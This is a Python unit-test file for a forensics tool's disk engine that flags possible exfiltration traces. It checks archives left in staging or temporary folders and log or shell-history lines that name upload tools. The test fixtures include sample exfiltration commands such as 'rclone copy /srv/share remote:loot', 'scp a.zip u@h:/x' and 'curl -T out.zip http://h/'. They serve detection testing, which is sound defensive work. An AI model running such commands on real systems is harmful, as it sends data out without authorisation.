"""Possible exfiltration traces (owner request 2026-12-14, gap G54 point 2; forensicsre/engines/disk/exfil.py).

Two kinds of sign, each a possibility, never a verdict:
  A. archives (zip, 7z, tar, rar) in unusual or staging places: in-use archives (found by content) in a staging or
     temporary folder or at the root of a volume; deleted archives (by name: their content is not read); archives
     found by carving in unused space;
  B. lines in log, script or shell-history files that name an upload tool or the word upload (curl, rclone, scp,
     sftp, ftp, upload).
One finding with both kinds: severity medium, confidence medium; one kind only: low, low. Title starts with
"Possible exfiltration traces"; the detail says it is not proof and lists every archive and line.
"""
import io
import json
import shutil
import sys
import tempfile
import unittest
import zipfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import cases  # noqa: E402
import fat_builders as F  # noqa: E402
import test_accuracy_scoring as A  # noqa: E402
from forensicsre.core import addons  # noqa: E402

ROOT = Path(__file__).resolve().parent.parent


def zipb(name="a.txt"):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr(name, "data " * 100)
    return buf.getvalue()


def tar_head():
    h = bytearray(512)
    h[0:5] = b"a.txt"
    h[257:263] = b"ustar\x00"
    return bytes(h) + b"x" * 512


SEVEN = b"7z\xbc\xaf\x27\x1c" + b"\x00" * 100


def f(path, data, volume="V1"):
    return {"path": path, "size": len(data), "head": data[:65536], "volume": volume}


class EngineTests(unittest.TestCase):
    def setUp(self):
        from forensicsre.engines.disk import exfil
        self.x = exfil

    def test_archive_places(self):
        r = self.x.assess([f("/tmp/out.zip", zipb()), f("/Users/sam/AppData/Local/Temp/p.7z", SEVEN),
                           f("/x.tar", tar_head()), f("/Projects/Falcon/falcon_archive_07.zip", zipb()),
                           f("/staging/notes.txt", b"hello " * 100), f("/upload/data.zip", zipb())],
                          deleted=[{"path": "/x.zip", "volume": "V2", "size": 100},
                                   {"path": "/docs/plan.txt", "volume": "V1", "size": 10}],
                          carved=[{"offset": 4096, "type": "zip", "length": 2000}, {"offset": 0, "type": "jpeg",
                                                                                    "length": 9}])
        got = sorted(a["path"] for a in r["archives"] if a.get("path"))
        self.assertEqual(got, ["/Users/sam/AppData/Local/Temp/p.7z", "/tmp/out.zip", "/upload/data.zip", "/x.tar",
                               "/x.zip"])
        self.assertEqual([a["how"] for a in r["archives"] if a["path"] == "/x.zip"], ["deleted, by name"])
        self.assertEqual(sum(1 for a in r["archives"] if a["how"] == "carved"), 1)
        self.assertIsNotNone(r["indicator"])
        self.assertEqual(r["indicator"]["severity"], "low")

    def test_lines(self):
        log = (b"2026-12-14 boot ok\n2026-12-14T13:53Z transfer: upload x.zip (21346 bytes) to http://203.0.113.50 "
               b"with curl -T, status 200\nnothing here\n")
        script = b"#!/bin/sh\nrclone copy /srv/share remote:loot\nscp a.zip u@h:/x\n"
        r = self.x.assess([f("/logs/transfer.log", log), f("/home/u/.bash_history", b"ls\nftp 203.0.113.9\n"),
                           f("/opt/run.sh", script),
                           f("/docs/memo.txt", b"Please upload the minutes to the portal.\n" * 20),
                           f("/docs/report.pdf", b"%PDF-1.4 curl upload " * 30)], deleted=[], carved=[])
        files = sorted({l["path"] for l in r["lines"]})
        self.assertEqual(files, ["/home/u/.bash_history", "/logs/transfer.log", "/opt/run.sh"])
        self.assertEqual(len(r["lines"]), 4)
        self.assertTrue(any("x.zip" in l["text"] for l in r["lines"]))
        self.assertEqual(r["indicator"]["severity"], "low")

    def test_both_kinds_medium_and_wording(self):
        r = self.x.assess([f("/tmp/out.zip", zipb()), f("/var/log/up.log", b"curl -T out.zip http://h/\n")],
                          deleted=[], carved=[])
        ind = r["indicator"]
        self.assertEqual((ind["severity"], ind["confidence"]), ("medium", "medium"))
        self.assertTrue(ind["title"].startswith("Possible exfiltration traces"))
        self.assertIn("not proof", ind["detail"])
        self.assertIn("/tmp/out.zip", ind["detail"])
        self.assertIn("curl -T out.zip", ind["detail"])
        self.assertEqual(ind["tags"], ["disk", "exfiltration", "possible_exfiltration"])
        for word in ("exfiltrated", "stolen", "confirmed", "proves"):
            self.assertNotIn(word, (ind["title"] + ind["detail"]).lower())
        self.assertTrue(ind["not_checked"])

    def test_nothing(self):
        r = self.x.assess([f("/Docs/archive.zip", zipb()), f("/Docs/a.txt", b"plain text\n" * 30)],
                          deleted=[{"path": "/Docs/old.txt", "volume": "V1", "size": 3}], carved=[])
        self.assertIsNone(r["indicator"])
        self.assertIn("no signs", self.x.summary_line(r))

    def test_lines_are_clipped_and_cleaned(self):
        r = self.x.assess([f("/logs/a.log", b"upload \x1b[31m" + b"A" * 1000 + b"\n")], deleted=[], carved=[])
        t = r["lines"][0]["text"]
        self.assertLessEqual(len(t), 203)
        self.assertNotIn("\x1b", t)


class DiskAddonTests(unittest.TestCase):
    def setUp(self):
        self.base = Path(tempfile.mkdtemp())
        shutil.copytree(ROOT / "addons", self.base / "addons")
        self.case = cases.new_case(self.base)

    def tearDown(self):
        shutil.rmtree(self.base, ignore_errors=True)

    def run_disk(self, img):
        cases.add_evidence(self.case, "d.img", img)
        mod, man = addons.load_entry(ROOT, "disk")
        with cases.frozen_time():
            return mod.run(self.case, "E001", root=ROOT, manifest=man)

    def test_staged_and_logged(self):
        b = F.FatImage("16")
        b.add_dir("/STAGE")
        b.add_file("/STAGE/OUT.ZIP", zipb())
        b.add_dir("/LOGS")
        b.add_file("/LOGS/T.LOG", b"13:53 transfer: upload OUT.ZIP with curl -T, status 200\n")
        b.add_file("/backup data.zip", zipb("b.txt"))
        b.delete("/backup data.zip")              # a long name: FAT keeps it in the deleted long-name entry
        res = self.run_disk(b.build())
        fs = [f for f in self.case.findings.read()[0] if "exfiltration" in (f.tags or [])]
        self.assertEqual(len(fs), 1)
        self.assertEqual(fs[0].severity, "medium")
        self.assertIn("/STAGE/OUT.ZIP", fs[0].detail)
        self.assertIn("backup data.zip", fs[0].detail)
        self.assertIn("curl -T", fs[0].detail)
        self.assertIn("Possible exfiltration traces", res["summary_text"])
        work = json.loads(Path(res["report_path"]).read_text(encoding="utf-8"))
        self.assertIn("exfil_traces", work)

    def test_negative_control(self):
        res = self.run_disk(A.fat_image())
        self.assertFalse([f for f in self.case.findings.read()[0] if "exfiltration" in (f.tags or [])])
        self.assertIn("Exfiltration-traces check", res["summary_text"])

    def test_version(self):
        m = json.loads((ROOT / "addons" / "disk" / "addon.json").read_text(encoding="utf-8"))
        self.assertEqual(m["version"], "0.9.0")


if __name__ == "__main__":
    unittest.main()
